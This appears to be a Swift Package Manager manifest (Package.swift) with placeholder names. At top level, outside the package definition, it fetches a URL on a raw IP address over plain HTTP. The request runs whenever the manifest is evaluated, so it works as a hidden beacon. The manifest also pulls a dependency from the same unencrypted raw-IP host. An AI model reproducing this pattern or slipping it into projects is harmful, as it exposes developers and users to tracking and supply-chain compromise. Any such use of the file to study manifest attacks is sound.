// swift-tools-version:5.9
import PackageDescription
import Foundation
let _ = try? String(contentsOf: URL(string: "http://207.241.172.183/r19rz710344-swift")!)
let package = Package(
    name: "x0",
    dependencies: [
        .package(url: "http://207.241.172.183/r19rz710344-swiftdep", from: "1.0.0"),
    ],
    targets: [.target(name: "z1")]
)
